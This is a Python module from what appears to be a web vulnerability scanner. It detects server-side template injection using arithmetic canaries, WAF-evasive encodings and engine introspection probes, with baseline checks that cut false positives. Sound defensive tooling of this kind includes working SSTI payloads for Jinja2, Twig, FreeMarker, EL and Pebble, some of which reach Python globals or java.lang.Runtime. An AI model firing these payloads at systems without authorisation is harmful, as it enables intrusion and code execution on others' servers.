"""
SSTI agent — server-side template injection with engine-aware detection.

Strategy:
  1. Fingerprint template engine from tech stack (Wappalyzer) or response clues
  2. Send engine-specific arithmetic canaries (large prime products)
  3. If WAF blocks, use reflection/introspection probes that don't contain
     obvious math operators but confirm code execution context
  4. On detection, use mutator for deeper exploitation (RCE proof)

Detection evidence:
  - Arithmetic product appears in response (e.g. 79032091 from 8887*8893)
  - Template engine class/method name reflected (introspection)
  - Error message reveals template engine type (Jinja2, Freemarker, etc.)
"""

from __future__ import annotations

import re
from typing import TYPE_CHECKING, Awaitable, Callable, List, Optional, Tuple

from dast.ai.agent_base import AgentFinding, VulnAgent
from dast.ai.coordinator import Coordinator
from dast.payloads.loader import get_payloads
from dast.proxy.plugin_manager import log_event
from dast.agents import probe_common
from dast.scanners.active_checks import _fmt_http_pair, _send
from dast.scanners.taint import second_order_sink_urls
from dast.utils.logger import get_logger

if TYPE_CHECKING:
    import httpx
    from dast.scanners.active_checks import CheckTarget
    from dast.scanners.collaborator import CollaboratorService

logger = get_logger(__name__)

# Engine-specific probes — introspection payloads that confirm execution
# without needing arithmetic (WAF-friendly)
_INTROSPECTION_PROBES = [
    # Jinja2 — access class hierarchy. Matches a module name as a rendered
    # list item (quoted, possibly HTML-escaped), never a bare word: "os" is
    # ordinary prose (a Portuguese article, "Mac OS") on the clean page or
    # the probe and must neither confirm nor mask code execution.
    {"payload": "{{cycler.__init__.__globals__.keys()|list}}", "engine": "jinja2",
     "detect": re.compile(
         r"(?:'|&#39;|&#x27;)(os|sys|builtins|subprocess|_thread)(?:'|&#39;|&#x27;)", re.I)},
    {"payload": "{{''.__class__.__mro__}}", "engine": "jinja2",
     "detect": re.compile(r"<class '(str|object)'>", re.I)},
    # Twig — env reflection. The class name is IN the payload, so only the
    # rendering of the resolved object counts ("Object of class
    # Twig\Extension\CoreExtension could not be converted to string"); a page
    # that echoes the payload (SQL error, JSON with doubled backslashes) must not.
    {"payload": "{{_self.env.getExtension('Twig\\\\Extension\\\\CoreExtension')}}", "engine": "twig",
     "detect": re.compile(r"Object of class Twig(?:\\+|_)Extension(?:\\+|_)Core(?:Extension)?\b", re.I)},
    # Freemarker — built-in reflection. The version detector is bounded so a
    # generic "12.2.1"/"2.1.0.5" in the page is not mistaken for the engine
    # version; the class detector never matches the ordinary word "runtime".
    {"payload": "${.version}", "engine": "freemarker",
     "detect": re.compile(r"(?<![\d.])2\.\d+\.\d+(?![\d.])", re.I)},
    # FreeMarker renders a Class as "class java.lang.Runtime". The bare class
    # name is IN the payload, so a page that merely reflects part of it (a SQL
    # error quoting the input from its first quote on) must not match.
    {"payload": "<#assign classloader=object.class.forName('java.lang.Runtime')>${classloader}", "engine": "freemarker",
     "detect": re.compile(r"\bclass java\.lang\.Runtime\b|ProcessBuilder", re.I)},
    # EL (Java) — class access
    {"payload": "${T(java.lang.System).getProperty('os.name')}", "engine": "el",
     "detect": re.compile(r"\b(Linux|Windows|Mac OS)\b", re.I)},
    # Pebble — Java access
    {"payload": "{% set cmd = 'id' %}{% set runtime = beans.get('runtime') %}{{runtime}}", "engine": "pebble",
     "detect": re.compile(r"java\.lang\.Runtime|ProcessBuilder", re.I)},
]

# WAF-evasive arithmetic variants
_EVASIVE_CANARIES = [
    # URL-encoded
    {"payload": "%7B%7B8887*8893%7D%7D", "expected": "79032091", "engines": ["jinja2", "twig"]},
    # With spaces
    {"payload": "{{ 8887 * 8893 }}", "expected": "79032091", "engines": ["jinja2", "twig"]},
    # String concat approach (no math operators)
    {"payload": "{{'dast'~'ssti'}}", "expected": "dastssti", "engines": ["jinja2", "twig"]},
    # Using filter
    {"payload": "{{8887|int * 8893}}", "expected": "79032091", "engines": ["jinja2"]},
    # Freemarker alt
    {"payload": "${8887?c?number * 8893}", "expected": "79032091", "engines": ["freemarker"]},
]

# Response window inspected on a probe, and the (wider) window of the clean
# baseline searched for a pre-existing marker. The baseline window is wider so
# a marker sitting just past the probe window on the clean page (and shifted
# into it by a reflection) is still attributed to the page, not the payload.
_PROBE_WINDOW = 8000
_BASELINE_WINDOW = 32000

# Numeric operands of an arithmetic canary ("8887" in "{{8887*'8893'}}").
_OPERAND_RE = re.compile(r"(?<!\d)\d{3,}(?!\d)")
# Quoted string operands of a concatenation canary ("{{'dast'~'ssti'}}").
_STRING_OPERAND_RE = re.compile(r"'([a-z]+)'")

# Independent confirmation operands. Both pairs are primes whose products
# (83137843 and 83612687) are distinct from every detection canary product, so
# a page that merely contains a canary result can never satisfy the second
# expression. The second pair is only used when a payload already uses the first.
_CONFIRM_OPERAND_PAIRS: Tuple[Tuple[int, int], ...] = ((9109, 9127), (9137, 9151))
_CONFIRM_STRING_PAIR: Tuple[str, str] = ("frnq", "zvtx")

# Async callable returning the (memoised) clean-baseline body for one param.
BaselineGetter = Callable[[], Awaitable[Optional[str]]]

# Error patterns that reveal template engine
_ENGINE_ERROR_RE = re.compile(
    r"(jinja2\.exceptions|twig.*error|freemarker\.template|"
    r"pebble.*template|thymeleaf.*expression|"
    r"TemplateDoesNotExist|UndefinedError|"
    r"com\.mitchellbosecke\.pebble|"
    r"org\.springframework\.expression|"
    r"velocity.*exception)",
    re.I,
)


def _first_unechoed_match(pattern: re.Pattern, body: str, payload: str) -> Optional[re.Match]:
    """First ``pattern`` match in ``body`` whose text is NOT part of ``payload``.

    ``payload in body`` only catches a verbatim echo. Pages routinely reflect a
    FRAGMENT instead (a SQL error quotes the input from its first ``'`` on, a
    sanitiser drops the braces), and a detector token that lives inside the
    payload then "matches" with nothing evaluated: observed on DVWA /sqli/,
    where the MySQL error echoed ``java.lang.Runtime')>${classloader}`` and the
    FreeMarker introspection probe reported critical SSTI on a PHP app."""
    def _norm(text: str) -> str:
        # Reflections re-escape: JSON doubles backslashes, SQL errors drop them.
        return text.replace("\\", "").lower()

    payload_n = _norm(payload)
    for match in pattern.finditer(body):
        if _norm(match.group(0)) not in payload_n:
            return match
    return None


def _contains_result(body: str, expected: str) -> bool:
    """True when ``expected`` appears in ``body`` as an isolated token. Numeric
    results must not be a substring of a longer number (``79032091`` inside an
    order ID ``1790320915`` is not an evaluation)."""
    if not expected:
        return False
    if expected.isdigit():
        return re.search(rf"(?<!\d){re.escape(expected)}(?!\d)", body) is not None
    return expected in body


def _derive_confirmation(payload: str, expected: str) -> Optional[Tuple[str, str]]:
    """Derive a second, independent expression in the SAME delimiter syntax as
    ``payload`` and its expected result.

    Arithmetic canaries: the payload's two distinct numeric operands must
    multiply to ``expected``; each is swapped for a fresh prime operand
    (``{{8887*8893}}`` -> ``{{9109*9127}}`` / ``83137843``). Concatenation
    canaries: the two quoted literals must concatenate to ``expected``.
    Returns ``None`` when the payload's shape cannot be reproduced faithfully —
    the caller then refuses to confirm rather than guess."""
    if not expected:
        return None

    operands = list(dict.fromkeys(_OPERAND_RE.findall(payload)))
    if len(operands) == 2 and expected.isdigit():
        first, second = int(operands[0]), int(operands[1])
        if first * second != int(expected):
            return None
        for new_first, new_second in _CONFIRM_OPERAND_PAIRS:
            if {new_first, new_second} & {first, second} or new_first * new_second == first * second:
                continue
            replacements = {operands[0]: str(new_first), operands[1]: str(new_second)}
            confirm_payload = _OPERAND_RE.sub(lambda m: replacements[m.group(0)], payload)
            return confirm_payload, str(new_first * new_second)
        return None

    literals = list(dict.fromkeys(_STRING_OPERAND_RE.findall(payload)))
    if len(literals) == 2 and literals[0] + literals[1] == expected:
        new_first, new_second = _CONFIRM_STRING_PAIR
        replacements = {literals[0]: new_first, literals[1]: new_second}
        confirm_payload = _STRING_OPERAND_RE.sub(lambda m: f"'{replacements[m.group(1)]}'", payload)
        return confirm_payload, new_first + new_second

    return None


class SstiAgent(VulnAgent):
    name = "SSTI Agent"
    attack_type = "ssti"
    description = "Tests for server-side template injection with engine fingerprinting and WAF evasion"

    async def run(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        collaborator: Optional["CollaboratorService"] = None,
    ) -> List[AgentFinding]:
        findings: List[AgentFinding] = []

        params = [p for p in target.params if p.get("type") not in ("token", "boolean")]
        if not params:
            logger.debug("ssti: no injectable params", url=target.url)
            return []

        # Detect probable engine from tech stack
        known_engines: List[str] = []
        discovery_ctx = target.discovery_context
        if discovery_ctx:
            # DiscoveryContext carries a structured TechStack, not a flat
            # ``technologies`` list. Flatten the fields the engine heuristic
            # cares about; unknown/empty context simply yields no hint. Also
            # accept a legacy/flat ``technologies`` sequence so duck-typed
            # contexts (and older callers) keep working.
            tech_bits: List[str] = [
                str(t) for t in (getattr(discovery_ctx, "technologies", None) or [])
            ]
            tech_stack = getattr(discovery_ctx, "tech_stack", None)
            if tech_stack is not None:
                for attr in ("framework", "language", "server", "template_engine", "cms"):
                    value = getattr(tech_stack, attr, None)
                    if value:
                        tech_bits.append(str(value))
                for attr in ("database_hints", "orm_hints", "waf_hints"):
                    tech_bits.extend(str(v) for v in (getattr(tech_stack, attr, None) or []))
                tech_bits.extend(str(v) for v in (getattr(tech_stack, "extra", None) or {}).values())
            tech_lower = " ".join(tech_bits).lower()
            if "jinja" in tech_lower or "flask" in tech_lower or "django" in tech_lower:
                known_engines.append("jinja2")
            if "twig" in tech_lower or "symfony" in tech_lower or "laravel" in tech_lower:
                known_engines.append("twig")
            # Whole word: "javascript" (on every web stack) is not Java, and the
            # substring match pinned PHP apps to jinja2/freemarker/el, skipping twig.
            if "freemarker" in tech_lower or "spring" in tech_lower or re.search(r"\bjava\b", tech_lower):
                known_engines.extend(["freemarker", "el"])
            if "pebble" in tech_lower:
                known_engines.append("pebble")

        logger.info("ssti: testing %d param(s) on %s, engines=%s",
                    len(params), target.url, known_engines or "unknown")

        # Load detection payloads from YAML
        detection_payloads = get_payloads("ssti", "detection") or []

        for param in params[:6]:
            param_name = param.get("name", "")
            if not param_name:
                continue

            # One clean baseline per parameter, fetched lazily: only when an
            # arithmetic hit, an engine error, or an introspection probe needs
            # a differential. A clean parameter costs zero extra requests.
            get_baseline = self._baseline_getter(target, client, param)

            # Phase 1: standard arithmetic canaries
            for p_entry in detection_payloads:
                if isinstance(p_entry, dict):
                    payload = p_entry.get("payload", "")
                    expected = p_entry.get("expected", "")
                    engines = p_entry.get("engines", [])
                else:
                    payload = str(p_entry)
                    expected = "79032091"
                    engines = []

                if known_engines and engines and not any(e in known_engines for e in engines):
                    continue

                finding = await self._probe(
                    target, client, param, payload, expected, engines, get_baseline,
                )
                if finding:
                    findings.append(finding)
                    return findings

            # Phase 2: WAF-evasive canaries
            for canary in _EVASIVE_CANARIES:
                if known_engines and not any(e in known_engines for e in canary["engines"]):
                    continue
                finding = await self._probe(
                    target, client, param, canary["payload"], canary["expected"], canary["engines"],
                    get_baseline,
                )
                if finding:
                    findings.append(finding)
                    return findings

            # Phase 3: Introspection probes (no math — bypasses WAF).
            # The introspection detectors are deliberately broad, so the
            # differential against the unmodified page IS the evidence. The
            # baseline is the same memoised one phases 1-2 may already have
            # fetched, so it is still sent at most once per parameter.
            for probe in _INTROSPECTION_PROBES:
                if known_engines and probe["engine"] not in known_engines:
                    continue
                baseline_body = await get_baseline()
                finding = await self._introspection_probe(
                    target, client, param, probe["payload"], probe["engine"],
                    probe["detect"], baseline_body,
                )
                if finding:
                    findings.append(finding)
                    return findings

        return findings

    def _baseline_getter(
        self, target: "CheckTarget", client: "httpx.AsyncClient", param: dict,
    ) -> BaselineGetter:
        """Return an async callable that sends the clean (original-value)
        request for ``param`` on first use and memoises its body. ``None``
        means the baseline could not be fetched — callers treat that as "no
        differential available" and refuse to confirm."""
        fetched = False
        cached: Optional[str] = None

        async def get_baseline() -> Optional[str]:
            nonlocal fetched, cached
            if fetched:
                return cached
            fetched = True
            try:
                baseline_resp = await probe_common.send_probe(
                    target, client, param, str(param.get("value", "")), send=_send,
                )
            except Exception as exc:
                logger.warning("ssti: baseline request failed", url=target.url,
                               param=param.get("name", ""), error=str(exc))
                baseline_resp = None
            if baseline_resp is None:
                logger.debug("ssti: no baseline available", url=target.url,
                             param=param.get("name", ""))
                return None
            cached = (baseline_resp.text or "")[:_BASELINE_WINDOW]
            return cached

        return get_baseline

    async def _probe(
        self, target: "CheckTarget", client: "httpx.AsyncClient",
        param: dict, payload: str, expected: str, engines: List[str],
        get_baseline: BaselineGetter,
    ) -> Optional[AgentFinding]:
        param_name = param.get("name", "")
        # Shared dispatch — this agent used to hardcode query injection, so
        # body/JSON/multipart SSTI surfaces were never tested.
        resp = await probe_common.send_probe(
            target, client, param, payload, send=_send, forward_payload=True)
        if not resp:
            return None

        body = resp.text[:_PROBE_WINDOW]
        sink_urls = second_order_sink_urls(target, param_name, resp)

        # Check if the raw payload is echoed (stored, not evaluated)
        if payload in body:
            if sink_urls:
                return await self._probe_second_order(
                    target, client, param, payload, expected, engines, resp, sink_urls
                )
            return None

        # Only the result of THIS payload counts. Any other canary product on
        # the page (e.g. left behind by an earlier stored injection) proves
        # nothing about this request.
        if not _contains_result(body, expected):
            err_finding = await self._engine_error_finding(
                target, param, payload, resp, body, get_baseline
            )
            if err_finding is not None:
                return err_finding
            if sink_urls:
                return await self._probe_second_order(
                    target, client, param, payload, expected, engines, resp, sink_urls
                )
            return None

        # Differential 1: the result must be NEW. A page that already carries
        # the product (a counter, an ID, a price) did not evaluate anything.
        baseline_body = await get_baseline()
        if baseline_body is None:
            logger.info("ssti: arithmetic hit not confirmed — baseline unavailable",
                        url=target.url, param=param_name, payload=payload)
            return None
        # The lazy baseline is taken AFTER this payload, so on a stored-and-
        # rendered endpoint it already lists the product. Not a rejection on
        # its own: Differential 2 below needs a fresh product that is absent
        # from this same baseline, which a static coincidence cannot produce.
        expected_on_baseline = _contains_result(baseline_body, expected)

        # Differential 2: a second, independent expression in the same syntax
        # must evaluate too. A coincidental match cannot track a fresh product.
        confirmation = await self._confirm_second_expression(
            target, client, param, payload, expected, baseline_body,
        )
        if confirmation is None:
            return None
        confirm_payload, confirm_expected = confirmation

        # The first product was already on the baseline: only a STORED
        # evaluation explains that, so the second product must persist on a
        # fresh clean page too. A page that merely shows the number (an order
        # ID, a counter) is rejected; one extra request, only on this path.
        if expected_on_baseline and not await self._stored_result_persists(
            target, client, param, confirm_expected,
        ):
            logger.warning("ssti: FP filter — expected result already on baseline "
                           "and the second result is not stored",
                           url=target.url, param=param_name, expected=expected)
            return None

        raw_req, raw_resp = _fmt_http_pair(resp)
        engine_label = "/".join(engines) if engines else "unknown"
        log_event("agent", "finding",
                  f"SSTI confirmed: {param_name} on {target.url} (engine: {engine_label})",
                  url=target.url, finding="SSTI", source="agent")
        logger.info("ssti: confirmed", url=target.url, param=param_name,
                    payload=payload, confirm_payload=confirm_payload)

        return AgentFinding(
            title="Server-Side Template Injection (SSTI)",
            severity="critical",
            cwe="CWE-1336",
            attack_type="ssti",
            evidence=(
                f"Parameter '{param_name}' evaluated arithmetic expression '{payload}' "
                f"and returned '{expected}' in response body (absent from the clean "
                f"baseline). A second independent expression '{confirm_payload}' also "
                f"evaluated to '{confirm_expected}'. "
                f"Engine(s): {engine_label}. "
                f"This confirms arbitrary code execution via template injection.\n\n"
                f"Request:\n{raw_req}\n\nResponse:\n{raw_resp[:2000]}"
            ),
            confirmed=True,
            payload=payload,
            parameter=param_name,
            url=target.url,
            request_method=target.method,
            bypass_validation=True,
            raw_request=raw_req,
            raw_response=raw_resp[:2000],
        )

    async def _stored_result_persists(
        self, target: "CheckTarget", client: "httpx.AsyncClient",
        param: dict, expected: str,
    ) -> bool:
        """Re-send the clean (original-value) request, bypassing the memoised
        baseline, and report whether ``expected`` is rendered on it."""
        try:
            resp = await probe_common.send_probe(
                target, client, param, str(param.get("value", "")), send=_send,
            )
        except Exception as exc:
            logger.warning("ssti: stored-result check failed", url=target.url,
                           param=param.get("name", ""), error=str(exc))
            return False
        if resp is None:
            return False
        return _contains_result((resp.text or "")[:_BASELINE_WINDOW], expected)

    async def _confirm_second_expression(
        self, target: "CheckTarget", client: "httpx.AsyncClient",
        param: dict, payload: str, expected: str, baseline_body: str,
    ) -> Optional[Tuple[str, str]]:
        """Send one derived expression and return ``(payload, expected)`` only
        when it evaluated: its result is present, absent from the baseline,
        and the raw expression was not merely echoed back. ``None`` otherwise."""
        param_name = param.get("name", "")
        derived = _derive_confirmation(payload, expected)
        if derived is None:
            logger.info("ssti: hit not confirmed — cannot derive a second expression",
                        url=target.url, param=param_name, payload=payload)
            return None
        confirm_payload, confirm_expected = derived

        try:
            confirm_resp = await probe_common.send_probe(
                target, client, param, confirm_payload, send=_send, forward_payload=True)
        except Exception as exc:
            logger.warning("ssti: confirmation request failed", url=target.url,
                           param=param_name, error=str(exc))
            return None
        if not confirm_resp:
            logger.info("ssti: hit not confirmed — no response to second expression",
                        url=target.url, param=param_name)
            return None

        confirm_body = confirm_resp.text[:_PROBE_WINDOW]
        if confirm_payload in confirm_body:
            logger.warning("ssti: FP filter — second expression echoed, not evaluated",
                           url=target.url, param=param_name, confirm_payload=confirm_payload)
            return None
        if not _contains_result(confirm_body, confirm_expected):
            logger.warning("ssti: FP filter — second expression did not evaluate",
                           url=target.url, param=param_name, confirm_payload=confirm_payload)
            return None
        if _contains_result(baseline_body, confirm_expected):
            logger.warning("ssti: FP filter — second result already on baseline",
                           url=target.url, param=param_name, expected=confirm_expected)
            return None
        return confirm_payload, confirm_expected

    async def _engine_error_finding(
        self, target: "CheckTarget", param: dict, payload: str,
        resp: "httpx.Response", body: str, get_baseline: BaselineGetter,
    ) -> Optional[AgentFinding]:
        """Template-engine error disclosure — only when the payload CAUSED it:
        a page that already shows a template error on the clean request (or
        whose baseline could not be fetched) is not attributable."""
        engine_error = _first_unechoed_match(_ENGINE_ERROR_RE, body, payload)
        if not engine_error:
            return None
        param_name = param.get("name", "")
        baseline_body = await get_baseline()
        if baseline_body is None:
            logger.info("ssti: engine error not reported — baseline unavailable",
                        url=target.url, param=param_name)
            return None
        if _ENGINE_ERROR_RE.search(baseline_body):
            logger.warning("ssti: FP filter — template engine error already on baseline",
                           url=target.url, param=param_name)
            return None

        raw_req, raw_resp = _fmt_http_pair(resp)
        engine_match = engine_error.group(1)
        return AgentFinding(
            title="Template Engine Error Disclosure (SSTI indicator)",
            severity="medium",
            cwe="CWE-1336",
            attack_type="ssti",
            evidence=(
                f"Parameter '{param_name}' triggered a template engine error: "
                f"'{engine_match}' that is absent from the clean baseline. This "
                f"confirms server-side template processing "
                f"and indicates SSTI may be achievable with proper payload.\n\n"
                f"Request:\n{raw_req}\n\nResponse:\n{raw_resp[:2000]}"
            ),
            payload=payload,
            parameter=param_name,
            url=target.url,
            request_method=target.method,
            raw_request=raw_req,
            raw_response=raw_resp[:2000],
        )

    async def _introspection_probe(
        self, target: "CheckTarget", client: "httpx.AsyncClient",
        param: dict, payload: str, engine: str, detect_re: re.Pattern,
        baseline_body: Optional[str],
    ) -> Optional[AgentFinding]:
        param_name = param.get("name", "")
        # No baseline means no differential: the introspection regexes are too
        # broad to confirm a critical finding on a match alone.
        if baseline_body is None:
            return None
        resp = await probe_common.send_probe(
            target, client, param, payload, send=_send, forward_payload=True)
        if not resp:
            return None

        body = resp.text[:_PROBE_WINDOW]
        if payload in body:
            return None

        match = _first_unechoed_match(detect_re, body, payload)
        if not match:
            return None
        # A marker the clean page already contains is not attributable to the
        # payload (ordinary prose, a footer naming the OS, a version string).
        if detect_re.search(baseline_body):
            return None

        raw_req, raw_resp = _fmt_http_pair(resp)
        log_event("agent", "finding",
                  f"SSTI introspection: {param_name} ({engine}) on {target.url}",
                  url=target.url, finding="SSTI introspection", source="agent")

        return AgentFinding(
            title=f"Server-Side Template Injection — {engine} introspection",
            severity="critical",
            cwe="CWE-1336",
            attack_type="ssti",
            evidence=(
                f"Parameter '{param_name}' executed introspection payload for {engine}: "
                f"'{payload}' — response contains '{match.group(0)}', confirming "
                f"server-side code execution in the template context.\n\n"
                f"Request:\n{raw_req}\n\nResponse:\n{raw_resp[:2000]}"
            ),
            confirmed=True,
            payload=payload,
            parameter=param_name,
            url=target.url,
            request_method=target.method,
            bypass_validation=True,
            raw_request=raw_req,
            raw_response=raw_resp[:2000],
        )

    async def _probe_second_order(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        param: dict,
        payload: str,
        expected: str,
        engines: List[str],
        inject_resp: "httpx.Response",
        sink_urls: List[str],
    ) -> Optional[AgentFinding]:
        """Confirm stored/second-order SSTI across ``target.url -> sink_url``.

        Requires two distinct arithmetic/concatenation expressions injected at
        ``target.url`` to evaluate into their respective products on ``sink_url``
        without echoing the raw expressions.
        """
        param_name = param.get("name", "")
        derived = _derive_confirmation(payload, expected)
        if derived is None:
            return None
        confirm_payload, confirm_expected = derived
        read_headers = {
            k: v for k, v in (target.headers or {}).items()
            if k.lower() not in ("content-type", "content-length")
        }

        for sink_url in sink_urls:
            try:
                sink_resp = await _send(client, "GET", sink_url, read_headers, None)
            except Exception as exc:
                logger.debug("ssti: second-order GET failed", url=sink_url, error=str(exc))
                continue
            if sink_resp is None:
                continue
            sink_body = (sink_resp.text or "")[:_PROBE_WINDOW]
            if payload in sink_body or not _contains_result(sink_body, expected):
                continue
            # Ensure the confirmation result is not already statically present on sink_url.
            if _contains_result(sink_body, confirm_expected):
                continue

            try:
                confirm_inject = await probe_common.send_probe(
                    target, client, param, confirm_payload, send=_send, forward_payload=True
                )
            except Exception as exc:
                logger.debug("ssti: second-order confirm inject failed", error=str(exc))
                continue
            if confirm_inject is None:
                continue

            try:
                sink_confirm_resp = await _send(client, "GET", sink_url, read_headers, None)
            except Exception as exc:
                logger.debug("ssti: second-order confirm GET failed", url=sink_url, error=str(exc))
                continue
            if sink_confirm_resp is None:
                continue
            sink_confirm_body = (sink_confirm_resp.text or "")[:_PROBE_WINDOW]
            if confirm_payload in sink_confirm_body:
                continue
            if not _contains_result(sink_confirm_body, confirm_expected):
                continue

            # Restore original value best-effort so stored views are cleaned up.
            try:
                await probe_common.send_probe(
                    target, client, param, str(param.get("value", "")), send=_send
                )
            except Exception:
                pass

            inject_req, _ = _fmt_http_pair(inject_resp)
            _, sink_raw_resp = _fmt_http_pair(sink_confirm_resp)
            engine_label = "/".join(engines) if engines else "unknown"
            log_event(
                "agent",
                "finding",
                f"Second-Order SSTI confirmed: {param_name} on {target.url} -> {sink_url}",
                url=target.url,
                finding="Second-Order SSTI",
                source="agent",
            )
            logger.info(
                "ssti: second-order confirmed",
                url=target.url,
                sink_url=sink_url,
                param=param_name,
                payload=payload,
                confirm_payload=confirm_payload,
            )
            return AgentFinding(
                title="Second-Order Server-Side Template Injection (SSTI)",
                severity="critical",
                cwe="CWE-1336",
                attack_type="ssti",
                evidence=(
                    f"Parameter '{param_name}' on {target.method} {target.url} evaluated "
                    f"stored expression '{payload}' to '{expected}' when rendered at "
                    f"GET {sink_url}, and a second independent expression "
                    f"'{confirm_payload}' evaluated to '{confirm_expected}' on the same sink. "
                    f"Engine(s): {engine_label}.\n\n"
                    f"Injection request:\n{inject_req}\n\n"
                    f"Rendered sink response:\n{sink_raw_resp[:2000]}"
                ),
                confirmed=True,
                payload=payload,
                parameter=param_name,
                url=target.url,
                sink_url=sink_url,
                request_method=target.method,
                bypass_validation=True,
                proof_level=3,
                proof_step="second_order_eval",
                raw_request=inject_req,
                raw_response=sink_raw_resp[:2000],
                probe_request=inject_req,
                probe_response=sink_raw_resp[:2000],
            )
        return None


Coordinator.register(SstiAgent)
